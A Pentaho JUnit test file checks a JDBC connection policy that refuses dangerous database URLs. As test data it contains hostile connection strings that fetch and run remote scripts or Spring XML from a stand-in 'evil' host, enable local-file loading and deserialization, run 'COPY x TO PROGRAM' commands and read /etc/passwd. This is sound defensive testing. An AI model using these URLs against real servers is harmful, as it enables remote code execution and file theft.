/*! ******************************************************************************
 *
 * Pentaho
 *
 * Copyright (C) 2026 by Pentaho Canada Inc. : http://www.pentaho.com
 *
 * Use of this software is governed by the Business Source License included
 * in the LICENSE.TXT file.
 *
 * Change Date: 2030-06-15
 ******************************************************************************/

package org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql;

import org.junit.Test;
import org.pentaho.reporting.libraries.base.config.HierarchicalConfiguration;

import java.sql.SQLException;
import java.util.Collections;
import java.util.Map;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;
import static org.junit.Assert.fail;

/** CWBA-298: embedded JDBC connections reports may open on the server. */
public class JdbcPolicyTest {
  /** The test configuration turns the policy off for the other suites (embedded test databases); on here. */
  @org.junit.Before
  public void policyOn() {
    org.pentaho.reporting.engine.classic.core.ClassicEngineBoot.getInstance().start();
    org.pentaho.reporting.engine.classic.core.ClassicEngineBoot.getInstance().getEditableConfig()
      .setConfigProperty( org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.JdbcPolicies.MODE, "ALLOW_LIST" );
  }

  @org.junit.After
  public void policyAsConfigured() {
    org.pentaho.reporting.engine.classic.core.ClassicEngineBoot.getInstance().getEditableConfig()
      .setConfigProperty( org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.JdbcPolicies.MODE, "OFF" );
  }

  private final JdbcPolicy p = JdbcPolicy.defaults();

  private String why( String driver, String url ) {
    return p.reason( driver, url, Collections.<String, String>emptyMap() );
  }

  @Test
  public void theStorysThreeAreRefused() {
    assertNotNull( why( "org.h2.Driver", "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'" ) );
    assertNotNull( why( "org.postgresql.Driver", "jdbc:postgresql://db/x?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://evil/x.xml" ) );
    assertNotNull( why( "com.mysql.cj.jdbc.Driver", "jdbc:mysql://db/x?allowLoadLocalInfile=true" ) );
  }

  @Test
  public void otherDangerousOptionsHoweverWritten() {
    String[] bad = { "jdbc:postgresql://db/x?sslfactory=a.B", "jdbc:postgresql://db/x?loggerFile=/tmp/x", "jdbc:postgresql://db/x?%73ocketFactory=a",
      "jdbc:postgresql://db/x?%2573ocketFactory=a", "jdbc:mysql://db/x?autoDeserialize=true", "jdbc:mysql://db/x?queryInterceptors=x.Y",
      "jdbc:sqlserver://db;socketFactoryClass=x.Y", "jdbc:h2:tcp://db/x;TRACE_LEVEL_FILE=3", "jdbc:postgresql://db/x?someNewFactory=a" };
    for ( String u : bad ) {
      assertNotNull( u, why( null, u ) );
    }
  }

  @Test
  public void filesUnknownDriversSchemesAndSqlConnect() {
    assertNotNull( why( "org.h2.Driver", "jdbc:h2:/etc/passwd" ) );
    assertNotNull( why( null, "jdbc:hsqldb:file:/tmp/x" ) );
    assertNotNull( why( "com.example.EvilDriver", "jdbc:postgresql://db/x" ) );
    assertNotNull( why( null, "jdbc:sqlite:/etc/passwd" ) );
    assertNotNull( p.reason( null, "jdbc:postgresql://db/x", Collections.singletonMap( "SQL_CONNECT", "COPY x TO PROGRAM 'id'" ) ) );
  }

  @Test
  public void embeddedH2AndHsqldbOnlyWhenTrusted() {
    assertNotNull( p.reason( null, "jdbc:h2:mem:x", Collections.<String, String>emptyMap(), false ) );
    assertNotNull( p.reason( null, "jdbc:hsqldb:mem:x", Collections.<String, String>emptyMap(), false ) );
    assertNull( p.reason( null, "jdbc:h2:mem:x", Collections.<String, String>emptyMap(), true ) );
    assertNotNull( p.reason( null, "jdbc:h2:file:/tmp/x", Collections.<String, String>emptyMap(), true ) );
  }

  @Test
  public void plainConnectionsAreAllowed() {
    assertNull( why( "org.postgresql.Driver", "jdbc:postgresql://db:5432/sales?ssl=true&sslmode=require" ) );
    assertNull( why( "com.mysql.cj.jdbc.Driver", "jdbc:mysql://db/sales?useSSL=true" ) );
    assertNull( why( null, "jdbc:sqlserver://db:1433;databaseName=sales;encrypt=true" ) );
    assertNull( why( "org.hsqldb.jdbcDriver", "jdbc:hsqldb:hsql://localhost:9001/sampledata" ) );
  }

  @Test
  public void olap4jConnections() {
    Map<String, String> none = Collections.emptyMap();
    assertNull( p.olapReason( "mondrian.olap4j.MondrianOlap4jDriver", "jdbc:mondrian:Jdbc=jdbc:hsqldb:hsql://localhost/sampledata;Catalog=mondrian:/SteelWheels", none, false ) );
    assertNull( p.olapReason( null, "jdbc:xmla:Server=https://olap.example.com/xmla", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc='jdbc:h2:mem:x;INIT=RUNSCRIPT FROM ''http://evil''';Catalog=x", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;DynamicSchemaProcessor=com.evil.P", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;JdbcDrivers=com.evil.Driver", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;Catalog=file:/etc/passwd", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;Catalog=/etc/passwd", none, false ) );
    assertNotNull( p.olapReason( "com.evil.Driver", "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:xmla:Server=file:///etc/passwd", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:other:x", none, false ) );
  }

  @Test
  public void theConfiguration() {
    HierarchicalConfiguration c = new HierarchicalConfiguration();
    assertEquals( JdbcPolicy.Mode.ALLOW_LIST, JdbcPolicies.from( c ).mode() );
    c.setConfigProperty( JdbcPolicies.MODE, "OFF" );
    assertNull( JdbcPolicies.from( c ) );
    c.setConfigProperty( JdbcPolicies.MODE, "JNDI_ONLY" );
    assertEquals( JdbcPolicy.Mode.JNDI_ONLY, JdbcPolicies.from( c ).mode() );
    c.setConfigProperty( JdbcPolicies.MODE, "ALLOW_LIST" );
    c.setConfigProperty( JdbcPolicies.SCHEMES, "postgresql, sqlite" );
    assertEquals( Collections.singleton( "postgresql" ), JdbcPolicies.from( c ).schemes() );
  }

  /** The provider refuses before loading the driver class or connecting. */
  @Test
  public void theDriverConnectionProviderRefusesFirst() throws Exception {
    String[][] refused = { { "org.h2.Driver", "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'" },
      { "org.postgresql.Driver", "jdbc:postgresql://db/x?socketFactory=x.Y" }, { "com.mysql.cj.jdbc.Driver", "jdbc:mysql://db/x?allowLoadLocalInfile=true" },
      { "com.example.NotADriverThatWouldBeLoaded", "jdbc:postgresql://db/x" } };
    for ( String[] r : refused ) {
      DriverConnectionProvider d = new DriverConnectionProvider();
      d.setDriver( r[ 0 ] );
      d.setUrl( r[ 1 ] );
      try {
        d.createConnection( null, null );
        fail( r[ 1 ] );
      } catch ( SQLException e ) {
        assertTrue( e.getMessage(), e.getMessage().contains( "isn't allowed on this server" ) );
      }
    }
    DriverConnectionProvider sqlConnect = new DriverConnectionProvider();
    sqlConnect.setUrl( "jdbc:postgresql://db/x" );
    sqlConnect.setProperty( "SQL_CONNECT", "COPY x TO PROGRAM 'id'" );
    try {
      sqlConnect.createConnection( null, null );
      fail();
    } catch ( SQLException e ) {
      assertTrue( e.getMessage(), e.getMessage().contains( "SQL_CONNECT" ) );
    }
    // an allowed URL goes on to the driver (none here: the failure is the driver's, not the policy's)
    DriverConnectionProvider ok = new DriverConnectionProvider();
    ok.setUrl( "jdbc:postgresql://127.0.0.1:1/x" );
    try {
      ok.createConnection( null, null );
    } catch ( SQLException e ) {
      assertTrue( e.getMessage(), !e.getMessage().contains( "isn't allowed on this server" ) );
    }
  }
}
